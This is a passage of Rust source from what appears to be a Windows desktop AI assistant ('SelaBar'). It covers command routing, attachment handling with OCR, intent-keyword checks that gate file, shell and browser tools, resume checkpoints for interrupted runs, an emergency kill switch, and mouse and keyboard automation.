        .any(|(t, o)| *t == "shell" && o != "Perintah selesai.");
    let final_say = if has_shell_out && !user_text.trim().is_empty() {
        let joined = substantive_outputs
            .iter()
            .map(|(t, o)| format!("[{}]\n{}", t, o))
            .collect::<Vec<_>>()
            .join("\n\n");
        match summarize_tool_result(&svc.store, Some(&svc.ui), surface, user_text, &joined).await {
            Ok(s) if !s.trim().is_empty() => clean_markdown(&s),
            _ => joined,
        }
    } else if substantive_outputs.iter().any(|(t, _)| {
        matches!(
            *t,
            "diagnose_system"
                | "shell"
                | "search_file"
                | "read_file"
                | "youtube_play"
                | "calendar_add"
                | "web_search"
                | "web_fetch"
                | "weather"
                | "currency_rate"
                | "rate_usd_idr"
        )
    }) {
        last_msg
    } else if !plan.say.trim().is_empty() {
        clean_markdown(&plan.say)
    } else {
        last_msg
    };

    say_if_enabled(svc, silent, &final_say);
    if surface == RouterSurface::Voice {
        set_voice_ui(svc, "Selesai", &final_say, Some(ui_steps));
    }
    ExecutionOutput {
        text: final_say,
        cmd: cmd_summary,
        cmd_ok: Some(true),
        ok: true,
    }
}

/// Unified command/text handler used by Voice (`silent: false`), Conversation Tab (`silent: true`), and Ask (`run_ask_harness`).
pub async fn handle_text_command(
    svc: &BackendServices,
    text: &str,
    silent: bool,
    surface: RouterSurface,
) -> String {
    handle_text_command_detailed(svc, text, silent, surface).await.text
}

pub fn format_attachment_summary(attachments: &[PastedAttachment]) -> String {
    attachments
        .iter()
        .map(|a| {
            let tag = match a.kind {
                AttachmentKind::Image => "IMG",
                AttachmentKind::File => "FILE",
            };
            format!("[{}: {}]", tag, a.name)
        })
        .collect::<Vec<_>>()
        .join(" ")
}

const MAX_WEB_SEARCHES_PER_TURN: usize = 2;
const MAX_WEB_FETCHES_PER_TURN: usize = 2;

pub fn user_explicitly_requested_file_ops(text: &str) -> bool {
    let low = text.to_ascii_lowercase();
    [
        "cari file",
        "search file",
        "folder",
        "direktori",
        "downloads",
        "download ",
        "desktop",
        "documents",
        "baca file",
        "read file",
        "hapus file",
        "delete file",
        "convert",
        "konversi",
        "kompres",
        "resize",
        "simpan ke",
        "save to",
        "powershell",
        "terminal",
        "cmd",
        "jalankan perintah",
        "run command",
        "c:\\",
        "d:\\",
    ]
    .iter()
    .any(|kw| low.contains(kw))
}

pub fn user_explicitly_requested_browser_or_desktop(text: &str) -> bool {
    let low = text.to_ascii_lowercase();
    [
        "browser",
        "chrome",
        "edge",
        "msedge",
        "firefox",
        "zen",
        "buka tab",
        "buka situs",
        "buka web",
        "buka link",
        "buka url",
        "buka aplikasi",
        "buka app",
        "open app",
        "open tab",
        "klik",
        "click",
        "isi form",
        "fill form",
        "submit",
        "scroll",
        "youtube",
        "whatsapp",
        "wa web",
    ]
    .iter()
    .any(|kw| low.contains(kw))
}

pub fn should_block_tool_for_image_qa(
    used_images: bool,
    user_text: &str,
    tool_name: &str,
) -> Option<&'static str> {
    if !used_images {
        return None;
    }
    if matches!(
        tool_name,
        "browser_snapshot" | "browser_act" | "desktop_snapshot" | "desktop_act" | "open_tab" | "open_app"
    ) && !user_explicitly_requested_browser_or_desktop(user_text)
    {
        return Some(
            "DIBLOKIR: Pengguna hanya bertanya soal dari gambar terlampir dan tidak meminta mengontrol browser atau layar. Jawab langsung dari gambar & pengetahuan dasarmu, atau jika gambar kurang jelas minta pengguna kirim ulang foto/teks yang lebih jelas.",
        );
    }
    if matches!(
        tool_name,
        "search_file" | "read_file" | "delete_file" | "shell"
    ) && !user_explicitly_requested_file_ops(user_text)
    {
        return Some(
            "DIBLOKIR: Pengguna tidak meminta mencari folder/file atau menjalankan perintah shell. Jawab langsung dari gambar terlampir dan pengetahuan dasarmu.",
        );
    }
    None
}

async fn build_user_message_with_attachments(
    svc: &BackendServices,
    text: &str,
    attachments: &[PastedAttachment],
) -> (Value, String, bool) {
    if attachments.is_empty() {
        return (json!({ "role": "user", "content": text }), text.to_string(), false);
    }

    let atts = attachments.to_vec();
    let ocr_opt = svc.ocr.clone();
    let include_img_path = user_explicitly_requested_file_ops(text);
    let (manifest, image_urls) = tokio::task::spawn_blocking(move || {
        use base64::Engine as _;
        let mut lines = vec!["[Lampiran dari pengguna]:".to_string()];
        let mut imgs: Vec<String> = Vec::new();
        for att in &atts {
            match att.kind {
                AttachmentKind::Image => {
                    if include_img_path {
                        lines.push(format!(
                            "- [IMG] {} (path: {}, size: {} bytes)",
                            att.name, att.path, att.size_bytes
                        ));
                    } else {
                        lines.push(format!("- [IMG] {}", att.name));
                    }
                }
                AttachmentKind::File => {
                    lines.push(format!(
                        "- [FILE] {} (path: {}, size: {} bytes)",
                        att.name, att.path, att.size_bytes
                    ));
                }
            }
            match att.kind {
                AttachmentKind::Image => {
                    if imgs.len() < 4 {
                        if let Ok(img) = image::open(&att.path) {
                            let scaled = if img.width() > 1536 || img.height() > 1536 {
                                img.resize(1536, 1536, image::imageops::FilterType::Triangle)
                            } else {
                                img
                            };
                            let mut buf = Vec::new();
                            let mut cur = std::io::Cursor::new(&mut buf);
                            if scaled.write_to(&mut cur, image::ImageFormat::Jpeg).is_ok() {
                                imgs.push(format!(
                                    "data:image/jpeg;base64,{}",
                                    base64::engine::general_purpose::STANDARD.encode(&buf)
                                ));
                            }
                        }
                    }
                    if let Some(eng) = ocr_opt.as_ref() {
                        if let Ok(ocr_raw) = eng.recognize_file(&att.path) {
                            let clean_ocr: String = ocr_raw.trim().chars().take(3500).collect();
                            if !clean_ocr.is_empty() {
                                lines.push(format!("  [OCR {}]: {}", att.name, clean_ocr));
                            }
                        }
                    }
                }
                AttachmentKind::File => {
                    if att.size_bytes <= 16_384 {
                        if let Ok(bytes) = std::fs::read(&att.path) {
                            if !bytes.contains(&0u8) {
                                if let Ok(txt) = String::from_utf8(bytes) {
                                    let clip: String = txt.trim().chars().take(4000).collect();
                                    if !clip.is_empty() {
                                        lines.push(format!(
                                            "  [Isi teks {}]:\n{}",
                                            att.name, clip
                                        ));
                                    }
                                }
                            }
                        }
                    } else {
                        lines.push(format!(
                            "  (File '{}' berukuran {} bytes; gunakan tool `shell` dengan path di atas jika perlu membaca atau mengekstrak isinya.)",
                            att.name, att.size_bytes
                        ));
                    }
                }
            }
        }
        (lines.join("\n"), imgs)
    })
    .await
    .unwrap_or_else(|_| (String::new(), Vec::new()));

    let plain_text = if manifest.is_empty() {
        text.to_string()
    } else {
        format!("{}\n\n{}", text, manifest)
    };
    if image_urls.is_empty() {
        return (json!({ "role": "user", "content": plain_text }), plain_text, false);
    }

    let mut parts: Vec<Value> = vec![json!({ "type": "text", "text": plain_text })];
    for url in image_urls {
        parts.push(json!({
            "type": "image_url",
            "image_url": { "url": url }
        }));
    }
    (json!({ "role": "user", "content": parts }), plain_text, true)
}

fn compact_step_summary(s: &str, max_chars: usize) -> String {
    let flat: String = s.split_whitespace().collect::<Vec<_>>().join(" ");
    let mut chars = flat.chars();
    let head: String = chars.by_ref().take(max_chars).collect();
    if chars.next().is_some() {
        format!("{}...", head.trim_end())
    } else {
        head
    }
}

fn surface_label(surface: RouterSurface) -> &'static str {
    match surface {
        RouterSurface::General => "ask",
        RouterSurface::Conversation => "chat",
        RouterSurface::Voice => "voice",
    }
}

pub fn is_continue_prompt(text: &str) -> bool {
    let norm: String = text
        .trim()
        .chars()
        .map(|c| if c.is_alphanumeric() { c.to_ascii_lowercase() } else { ' ' })
        .collect();
    let clean: String = norm.split_whitespace().collect::<Vec<_>>().join(" ");
    matches!(
        clean.as_str(),
        "lanjut"
            | "lanjutin"
            | "lanjutkan"
            | "teruskan"
            | "terusin"
            | "ulang"
            | "ulangi"
            | "coba lagi"
            | "resume"
            | "continue"
            | "retry"
            | "sambung"
            | "sambungin"
    ) || clean.starts_with("lanjut ")
        || clean.starts_with("lanjutin ")
        || clean.starts_with("lanjutkan ")
        || clean.starts_with("teruskan ")
        || clean.starts_with("coba lagi ")
}

pub fn format_interrupted_context(cp: &InterruptedCheckpoint) -> String {
    let mut lines = vec![
        "[KONTEKS EKSEKUSI TERHENTI SEBELUMNYA]".to_string(),
        format!("Prompt awal: {}", cp.original_prompt.trim()),
    ];
    if !cp.surface.trim().is_empty() {
        lines.push(format!("Surface: {}", cp.surface.trim()));
    }
    lines.push(format!("Alasan terhenti/gagal: {}", cp.reason.trim()));
    lines.push("Langkah yang sudah dijalankan:".to_string());
    if cp.steps.is_empty() {
        lines.push("- (belum ada tool yang sempat dijalankan)".to_string());
    } else {
        let start = cp.steps.len().saturating_sub(8);
        for st in &cp.steps[start..] {
            let status = if st.ok { "OK" } else { "GAGAL" };
            let args_part = if st.args.trim().is_empty() {
                String::new()
            } else {
                format!("({})", st.args.trim())
            };
            lines.push(format!(
                "- [{}] {}{} -> {}",
                status,
                st.tool.trim(),
                args_part,
                st.summary.trim()
            ));
        }
    }
    if !cp.partial_note.trim().is_empty() {
        lines.push(format!("Catatan parsial: {}", cp.partial_note.trim()));
    }
    lines.push(
        "ATURAN LANJUTKAN: Jika pesan user meminta melanjutkan ('lanjut', 'lanjutin', 'teruskan', 'coba lagi', dsb.) atau masih melanjutkan tugas di atas, LANJUTKAN dari langkah yang gagal atau belum selesai dengan memanfaatkan konteks di atas (jangan ulangi langkah [OK] dari awal kecuali perlu, dan jika tool sebelumnya gagal pada URL/argumen yang sama — mis. diblokir anti-bot — gunakan strategi atau sumber alternatif seperti web_search atau pendekatan lain). Jika user menanyakan topik baru yang sama sekali berbeda, fokus pada permintaan baru user."
            .to_string(),
    );
    lines.join("\n")
}

struct RunCheckpointGuard {
    store: StoreManager,
    ui: UiSender,
    session_id: String,
    surface_label: String,
    original_prompt: String,
    cancel: Option<Arc<AtomicBool>>,
    steps: Vec<InterruptedStep>,
    failure_reason: Option<String>,
    partial_note: String,
    finished_ok: bool,
}

impl Drop for RunCheckpointGuard {
    fn drop(&mut self) {
        if self.finished_ok {
            set_session_interrupted(
                &self.store,
                Some(&self.ui),
                Some(&self.session_id),
                None,
            );
            return;
        }
        let reason = if is_cancelled(&self.cancel) {
            self.failure_reason
                .clone()
                .filter(|s| !s.trim().is_empty())
                .unwrap_or_else(|| "Dihentikan oleh pengguna (Stop)".to_string())
        } else if let Some(r) = self.failure_reason.as_ref().filter(|s| !s.trim().is_empty()) {
            r.clone()
        } else {
            "Eksekusi terhenti di tengah jalan".to_string()
        };
        let cp = InterruptedCheckpoint {
            original_prompt: self.original_prompt.clone(),
            reason,
            at: now_unix_ms(),
            surface: self.surface_label.clone(),
            steps: self.steps.clone(),
            partial_note: self.partial_note.clone(),
        };
        set_session_interrupted(
            &self.store,
            Some(&self.ui),
            Some(&self.session_id),
            Some(cp),
        );
    }
}

pub async fn handle_text_command_detailed(
    svc: &BackendServices,
    text: &str,
    silent: bool,
    surface: RouterSurface,
) -> ExecutionOutput {
    execute_command_inner(svc, text, &[], silent, surface, None, None, None, false).await
}

/// Executes a command directly via SelaBar's local intents/AI without delegating back to
/// external OpenBot or Muse VM webhooks (prevents recursion from incoming `/mcp` & `/webhook`).
pub async fn handle_text_command_direct(
    svc: &BackendServices,
    text: &str,
    silent: bool,
) -> String {
    execute_command_inner(
        svc,
        text,
        &[],
        silent,
        RouterSurface::General,
        None,
        None,
        None,
        true,
    )
    .await
    .text
}

pub async fn handle_text_command_with_attachments(
    svc: &BackendServices,
    text: &str,
    attachments: &[PastedAttachment],
    silent: bool,
    surface: RouterSurface,
) -> ExecutionOutput {
    execute_command_inner(svc, text, attachments, silent, surface, None, None, None, false).await
}

pub async fn handle_text_command_for_session(
    svc: &BackendServices,
    text: &str,
    attachments: &[PastedAttachment],
    silent: bool,
    surface: RouterSurface,
    session_id: Option<String>,
    cancel: Option<Arc<AtomicBool>>,
) -> ExecutionOutput {
    execute_command_inner(
        svc,
        text,
        attachments,
        silent,
        surface,
        None,
        session_id,
        cancel,
        false,
    )
    .await
}

pub async fn run_ask_harness(svc: &BackendServices, run_id: u64, text: &str) {
    run_ask_harness_with_attachments(svc, run_id, text, &[], None).await;
}

pub async fn run_ask_harness_cancellable(
    svc: &BackendServices,
    run_id: u64,
    text: &str,
    cancel: Option<Arc<AtomicBool>>,
) {
    run_ask_harness_with_attachments(svc, run_id, text, &[], cancel).await;
}

pub async fn run_ask_harness_with_attachments(
    svc: &BackendServices,
    run_id: u64,
    text: &str,
    attachments: &[PastedAttachment],
    cancel: Option<Arc<AtomicBool>>,
) {
    let raw_trimmed = text.trim();
    let effective_prompt = if raw_trimmed.is_empty() && !attachments.is_empty() {
        "Analisis lampiran ini.".to_string()
    } else {
        raw_trimmed.to_string()
    };
    struct AskFinishGuard<'a> {
        ctrl: &'a crate::backend::AskRunController,
        run_id: u64,
    }
    impl Drop for AskFinishGuard<'_> {
        fn drop(&mut self) {
            self.ctrl.finish_run(self.run_id);
        }
    }
    let _finish_guard = AskFinishGuard {
        ctrl: &svc.ask_ctrl,
        run_id,
    };
    if effective_prompt.is_empty() || is_cancelled(&cancel) {
        return;
    }
    let session_id = crate::logic::router::active_session_id(&svc.store);
    let out = execute_command_inner(
        svc,
        &effective_prompt,
        attachments,
        true,
        RouterSurface::General,
        Some(run_id),
        Some(session_id.clone()),
        cancel.clone(),
        false,
    )
    .await;
    if is_cancelled(&cancel) {
        svc.ask_ctrl.finish_run(run_id);
        return;
    }
    if !out.text.trim().is_empty() {
        let user_log = if attachments.is_empty() {
            effective_prompt.clone()
        } else {
            let sum = format_attachment_summary(attachments);
            format!("{} {}", sum, effective_prompt).trim().to_string()
        };
        convo_remember_in_session(
            &svc.store,
            Some(&svc.ui),
            Some(&session_id),
            "user",
            &user_log,
            "",
            None,
        );
        convo_remember_in_session(
            &svc.store,
            Some(&svc.ui),
            Some(&session_id),
            "assistant",
            &out.text,
            &out.cmd,
            out.cmd_ok,
        );
    }
    svc.ask_ctrl.finish_run(run_id);
    svc.ui.send(UiEvent::AskResponse {
        run_id,
        ok: out.ok,
        text: out.text,
        proposal: None,
    });
}

fn is_cancelled(cancel: &Option<Arc<AtomicBool>>) -> bool {
    cancel.as_ref().is_some_and(|c| c.load(Ordering::Relaxed))
}

fn cancelled_output() -> ExecutionOutput {
    ExecutionOutput {
        text: String::new(),
        cmd: String::new(),
        cmd_ok: Some(false),
        ok: false,
    }
}

/// Immediately halts all active AI tasks, voice pipelines, realtime duplex audio,
/// guide overlays, and active screen ring streaming.
pub fn trigger_emergency_kill_switch(svc: &BackendServices) {
    svc.ask_ctrl.cancel_active(&svc.approval, &svc.pipe);
    svc.convo_ctrl.cancel_active(&svc.approval, &svc.pipe);
    svc.voice.cancel_all_voice();
    svc.realtime_live.stop();
    svc.guide_overlay.clear();
    svc.ui.send(UiEvent::GuideOverlayClear);
    svc.ui.send(UiEvent::VoiceLiveActive(false));
    svc.screen_ring.stop_session();
}

fn push_guide_annotations(svc: &BackendServices, steps: Vec<crate::events::GuideAnnotation>) {
    svc.guide_overlay.ensure_window_started(svc.ui.clone());
    svc.voice.hotkeys.set_escape_captured(true);
    svc.guide_overlay.set_steps(steps.clone());
    svc.ui.send(UiEvent::GuideOverlaySet(steps));
}

fn active_screen_center() -> (i32, i32) {
    let _px = crate::backend::screen_ring::PhysicalPixels::enter();
    unsafe {
        let sw = windows::Win32::UI::WindowsAndMessaging::GetSystemMetrics(
            windows::Win32::UI::WindowsAndMessaging::SM_CXSCREEN,
        )
        .max(640);
        let sh = windows::Win32::UI::WindowsAndMessaging::GetSystemMetrics(
            windows::Win32::UI::WindowsAndMessaging::SM_CYSCREEN,
        )
        .max(480);
        (sw / 2, sh / 2)
    }
}

fn fg_right_click_xy(x: i32, y: i32) -> Result<(), String> {
    use windows::Win32::UI::Input::KeyboardAndMouse::{
        SendInput, INPUT, INPUT_0, INPUT_MOUSE, MOUSEEVENTF_RIGHTDOWN, MOUSEEVENTF_RIGHTUP,
        MOUSEINPUT,
    };
    let _px = crate::backend::screen_ring::PhysicalPixels::enter();
    unsafe {
        let _ = windows::Win32::UI::WindowsAndMessaging::SetCursorPos(x, y);
    }
    let mk = |f| INPUT {
        r#type: INPUT_MOUSE,
        Anonymous: INPUT_0 {
            mi: MOUSEINPUT {
                dx: 0,
                dy: 0,
                mouseData: 0,
                dwFlags: f,
                time: 0,
                dwExtraInfo: ui_auto::SELABAR_SYNTHETIC_INPUT_TAG,
            },
        },
    };
    let inputs = [mk(MOUSEEVENTF_RIGHTDOWN), mk(MOUSEEVENTF_RIGHTUP)];
    let sent = unsafe { SendInput(&inputs, std::mem::size_of::<INPUT>() as i32) };
    if sent != inputs.len() as u32 {
        return Err("SendInput klik kanan gagal".to_string());
    }
    Ok(())
}

pub(crate) fn action_needs_uia_table(args: &Map<String, Value>) -> bool {
    let act = args
        .get("action")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    if matches!(
        act.as_str(),
        "zoom_in"
            | "zoom_out"
            | "zoom_reset"
            | "next_tab"
            | "prev_tab"
            | "new_tab"
            | "close_tab"
            | "back"
            | "forward"
            | "reload"
            | "find"
            | "maximize"
            | "full_screen"
            | "fullscreen"
            | "minimize"
            | "restore"
            | "wait"
            | "key"
            | "scroll"
    ) {
        return false;
    }
    if args.get("elem_id").and_then(|v| v.as_u64()).unwrap_or(0) > 0 {
        return true;
    }
    if let Some(t) = args.get("target").and_then(|v| v.as_str()) {
        if parse_hash_elem_id(t).is_some() {
            return true;
        }
    }
    let has_direct_xy = (args.get("x").is_some() && args.get("y").is_some())
        || (args.get("norm_x").is_some() && args.get("norm_y").is_some());
    if has_direct_xy {
        return false;
    }
    // `focus` and target-based `type` benefit directly from exact UIA Edit/control bounds
    // before falling back to Dexter-1 / Vision Cloud.
    act == "focus" || (act == "type" && args.get("target").and_then(|v| v.as_str()).is_some_and(|s| !s.trim().is_empty()))
}

async fn execute_single_unified_action(
    svc: &BackendServices,
    args: &Map<String, Value>,
    table: &ui_auto::ElementTable,
    fast_batch_calm: bool,
) -> Result<String, String> {
    let g_str = |k: &str| args.get(k).and_then(|v| v.as_str()).unwrap_or("").trim().to_string();
    let act = g_str("action").to_ascii_lowercase();
    let s = svc.store.get_settings();

    // Instant navigation / tab / zoom shortcuts
    match act.as_str() {
        "zoom_in" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::ZoomIn, true),
        "zoom_out" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::ZoomOut, true),
        "zoom_reset" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::ZoomReset, true),
        "next_tab" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::NextTab, true),
        "prev_tab" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::PrevTab, true),
        "new_tab" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::NewTab, true),
        "close_tab" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::CloseTab, true),
        "back" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::NavBack, true),
        "forward" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::NavForward, true),
        "reload" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::Reload, true),
        "find" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::FindInPage, true),
        "maximize" | "full_screen" | "fullscreen" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::MaximizeWindow, true),
        "minimize" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::MinimizeWindow, true),
        "restore" | "unmaximize" => return execute_instant_desktop_action_inner(svc, &crate::logic::intent::InstantDesktopAction::RestoreWindow, true),
        "wait" => {
            let ms = args.get("amount").and_then(|v| v.as_u64()).unwrap_or(300).min(5_000);
            tokio::time::sleep(Duration::from_millis(ms)).await;
            return Ok(format!("Menunggu {} ms.", ms));
        }
        _ => {}
    }

    let mut elem_id = args.get("elem_id").and_then(|v| v.as_u64()).unwrap_or(0) as u32;
    let target_str = g_str("target");
    let mut x = args.get("x").and_then(|v| v.as_i64()).map(|v| v as i32);
    let mut y = args.get("y").and_then(|v| v.as_i64()).map(|v| v as i32);

    // Direct Vision-First normalized screenshot coordinates (`norm_x`/`norm_y` in 0..=1000).
    if x.is_none() || y.is_none() {
        if let (Some(nx), Some(ny)) = (
            args.get("norm_x").and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f.round() as i64))),
            args.get("norm_y").and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f.round() as i64))),
        ) {
            let srect = physical_screen_rect_for_svc(svc);
            if let Some((px, py)) = map_norm1000_to_screen_px(nx, ny, srect) {
                x = Some(px);
                y = Some(py);
            }
        }
    }

    let had_explicit_xy = x.is_some() && y.is_some();

    if elem_id == 0 && (x.is_none() || y.is_none()) && !target_str.is_empty() {
        if let Some(id_num) = parse_hash_elem_id(&target_str) {
            elem_id = id_num;
        } else {
            // For `action="type"` with a named target (e.g. "Type a message", "Ask anything"),
            // prefer an exact UIA `Edit`/`Search`/`Document` control first so Dexter-1 0.8B never
            // misfires onto chat wallpaper or the far-right voice-note Microphone button!
            let uia_edit_hit = if act == "type" {
                let hit_existing = crate::logic::grounding::match_uia_edit_target(&target_str, table);
                if hit_existing.is_some() {
                    hit_existing
                } else if table.elements.is_empty() {
                    let fresh_tbl = tokio::task::spawn_blocking(|| ui_auto::capture_element_table(None, 80))
                        .await
                        .unwrap_or_default();
                    svc.screen_ring.update_uia_hash(fresh_tbl.hash);
                    crate::logic::grounding::match_uia_edit_target(&target_str, &fresh_tbl)
                } else {
                    None
                }
            } else {
                None
            };

            if let Some(hit) = uia_edit_hit {
                crate::backend::logfile::append(&format!(
                    "[grounding] tier=1 source={} query={:?} xy=({},{}) conf={:.2}",
                    hit.source, target_str, hit.x, hit.y, hit.confidence
                ));
                x = Some(hit.x);
                y = Some(hit.y);
            } else if let Some(hit) = resolve_target_with_svc(svc, &target_str, table).await {
                if let Some(eid) = hit.elem_id {
                    elem_id = eid;
                } else {
                    x = Some(hit.x);
                    y = Some(hit.y);
                }
            } else {
                return Err(format!("Target '{}' tidak ditemukan di layar.", target_str));
            }
        }
    }

    let text = g_str("text");
    let dir = {
        let d = g_str("dir").to_ascii_lowercase();
        if d.is_empty() { "down".to_string() } else { d }
    };
    let amount = args.get("amount").and_then(|v| v.as_i64()).unwrap_or(5) as i32;
    let key = g_str("key");

    if act == "hover" || act == "move" {
        let (hx, hy) = if elem_id > 0 {
            let Some(el) = table.find_by_id(elem_id) else {
                return Err(format!("Elemen #{} tidak ditemukan.", elem_id));
            };
            (el.cx, el.cy)
        } else if let (Some(px), Some(py)) = (x, y) {
            (px, py)
        } else {
            return Err("hover membutuhkan elem_id, target, norm_x/norm_y, atau koordinat x, y.".to_string());
        };
        let before_thumb = svc.screen_ring.capture_gray_thumb_now();
        svc.guide_overlay.ensure_window_started(svc.ui.clone());
        svc.guide_overlay.set_pointer_acting(hx, hy, "Arahkan kursor");
        {
            let _px = crate::backend::screen_ring::PhysicalPixels::enter();
            unsafe {
                let _ = windows::Win32::UI::WindowsAndMessaging::SetCursorPos(hx, hy);
            }
        }
        tokio::time::sleep(Duration::from_millis(240)).await;
        let verify_suffix = if let (Some(b), Some(a)) =
            (before_thumb, svc.screen_ring.capture_gray_thumb_now())
        {
            let mad = crate::backend::screen_ring::compute_mad_96x60(&b, &a);
            if mad >= 0.35 {
                " [layar berubah]"
            } else {
                if !had_explicit_xy && !target_str.is_empty() {
                    crate::logic::grounding::record_dexter_miss(&target_str);
                }
                " [layar belum berubah — cek posisi hover/submenu]"
            }
        } else {
            ""
        };
        return Ok(format!("Hover di ({}, {}).{}", hx, hy, verify_suffix));
    }

    if act == "right_click" {
        let (rx, ry) = if elem_id > 0 {
            let Some(el) = table.find_by_id(elem_id) else {
                return Err(format!("Elemen #{} tidak ditemukan.", elem_id));
            };
            (el.cx, el.cy)
        } else if let (Some(px), Some(py)) = (x, y) {
            (px, py)
        } else {
            return Err("right_click membutuhkan elem_id, target, norm_x/norm_y, atau koordinat x, y.".to_string());
        };
        svc.guide_overlay.ensure_window_started(svc.ui.clone());
        svc.guide_overlay.set_pointer_acting(rx, ry, "Klik kanan");
        fg_right_click_xy(rx, ry)?;
        return Ok(format!("Klik kanan di ({}, {}).", rx, ry));
    }

    let cmd = match act.as_str() {
        "press" | "click" => {
            if let (Some(px), Some(py)) = (x, y) {
                crate::logic::line_dsl::DslCommand::ClickXY(px, py)
            } else if elem_id > 0 {
                if act == "press" {
                    crate::logic::line_dsl::DslCommand::PressElem(elem_id)
                } else {
                    crate::logic::line_dsl::DslCommand::ClickElem(elem_id)
                }
            } else {
                return Err("click/press membutuhkan target, norm_x/norm_y, elem_id, atau koordinat x, y.".to_string());
            }
        }
        "double_click" | "double_click_xy" => {
            if let (Some(px), Some(py)) = (x, y) {
                crate::logic::line_dsl::DslCommand::DoubleClickXY(px, py)
            } else if elem_id > 0 {
                let Some(el) = table.find_by_id(elem_id) else {
                    return Err(format!("Elemen #{} tidak ditemukan.", elem_id));
                };
                crate::logic::line_dsl::DslCommand::DoubleClickXY(el.cx, el.cy)
            } else {
                return Err("double_click membutuhkan target, norm_x/norm_y, elem_id, atau koordinat x, y.".to_string());
            }
        }
        "type" => {
            let do_clear = args.get("clear").and_then(|v| v.as_bool()).unwrap_or(false);
            let do_submit = args
                .get("submit")
                .or_else(|| args.get("press_enter"))
                .or_else(|| args.get("enter"))
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            if let (Some(px), Some(py)) = (x, y) {
                let before_thumb = svc.screen_ring.capture_gray_thumb_now();
                svc.guide_overlay.ensure_window_started(svc.ui.clone());
                svc.guide_overlay.set_pointer_acting(px, py, "Mengetik...");
                fg_click_xy(px, py, false)?;
                tokio::time::sleep(Duration::from_millis(75)).await;
                let fg_hwnd = unsafe {
                    windows::Win32::UI::WindowsAndMessaging::GetForegroundWindow().0 as isize
                };
                if ui_auto::is_focused_control_editable(fg_hwnd) == Some(false) {
                    if !had_explicit_xy && !target_str.is_empty() {
                        crate::logic::grounding::record_dexter_miss(&target_str);
                    }
                    return Err(format!(
                        "Area di ({}, {}) bukan kotak teks yang bisa diketik — gunakan inspect_screen/screen_inspect untuk memilih elemen Edit atau norm_x/norm_y tepat di kotak ketik.",
                        px, py
                    ));
                }
                if do_clear {
                    let _ = tokio::task::spawn_blocking(|| {
                        let _ = win::send_keys("ctrl+a");
                        std::thread::sleep(Duration::from_millis(35));
                        let _ = win::send_keys("backspace");
                        std::thread::sleep(Duration::from_millis(35));
                    })
                    .await;
                }
                if text.chars().count() <= 80 {
                    let text_c = text.clone();
                    tokio::task::spawn_blocking(move || ui_auto::type_text_paced(&text_c))
                        .await
                        .map_err(|e| e.to_string())??;
                } else {
                    win::paste_text(&text, svc.ui.get_hwnd())?;
                }
                tokio::time::sleep(Duration::from_millis(90)).await;
                let screen_changed = if let (Some(b), Some(a)) =
                    (before_thumb, svc.screen_ring.capture_gray_thumb_now())
                {
                    crate::backend::screen_ring::compute_mad_96x60(&b, &a) >= 0.30
                } else {
                    true
                };
                if !text.is_empty() && !screen_changed {
                    if !had_explicit_xy && !target_str.is_empty() {
                        crate::logic::grounding::record_dexter_miss(&target_str);
                    }
                    return Ok(format!(
                        "Mengetik '{}' di ({}, {}). [layar belum berubah — kotak input kemungkinan tidak terfokus! JANGAN klik tombol Kirim/Mic sebelum teks terlihat di kotak ketik; pakai screen_inspect/inspect_screen untuk memilih elemen Edit atau kirim norm_x/norm_y tepat di kotak input.]",
                        text, px, py
                    ));
                }
                if do_submit {
                    tokio::time::sleep(Duration::from_millis(45)).await;
                    let _ = tokio::task::spawn_blocking(|| win::send_keys("enter")).await;
                }
                return Ok(format!(
                    "Mengetik '{}'{} di ({}, {}). [layar berubah]",
                    text,
                    if do_submit { " + Enter" } else { "" },
                    px,
                    py
                ));
            } else if elem_id > 0 {
                if do_clear || do_submit {
                    if do_clear {
                        if let Some(el) = table.find_by_id(elem_id) {
                            let _ = fg_click_xy(el.cx, el.cy, false);
                            tokio::time::sleep(Duration::from_millis(55)).await;
                            let _ = tokio::task::spawn_blocking(|| {
                                let _ = win::send_keys("ctrl+a");
                                std::thread::sleep(Duration::from_millis(35));
                                let _ = win::send_keys("backspace");
                                std::thread::sleep(Duration::from_millis(35));
                            })
                            .await;
                        }
                    }
                    let msg = dispatch_dsl_command_ext(
                        svc,
                        &crate::logic::line_dsl::DslCommand::TypeElem {
                            id: elem_id,
                            text: text.clone(),
                        },
                        table,
                        &s.dn_ai_access_mode,
                        "adaptive",
                        "SelaBar AI",
                        fast_batch_calm,
                    )
                    .await?;
                    if do_submit && !msg.contains("[layar belum berubah") {
                        tokio::time::sleep(Duration::from_millis(45)).await;
                        let _ = tokio::task::spawn_blocking(|| win::send_keys("enter")).await;
                    }
                    return Ok(format!(
                        "{}{}",
                        msg,
                        if do_submit && !msg.contains("[layar belum berubah") {
                            " (+ Enter)"
                        } else {
                            ""
                        }
                    ));
                }
                crate::logic::line_dsl::DslCommand::TypeElem { id: elem_id, text }
            } else {
                let before_thumb = svc.screen_ring.capture_gray_thumb_now();
                if do_clear {
                    let _ = tokio::task::spawn_blocking(|| {
                        let _ = win::send_keys("ctrl+a");
                        std::thread::sleep(Duration::from_millis(35));
                        let _ = win::send_keys("backspace");
                        std::thread::sleep(Duration::from_millis(35));
                    })
                    .await;
                }
                win::paste_text(&text, svc.ui.get_hwnd())?;
                tokio::time::sleep(Duration::from_millis(80)).await;
                let screen_changed = if let (Some(b), Some(a)) =
                    (before_thumb, svc.screen_ring.capture_gray_thumb_now())
                {
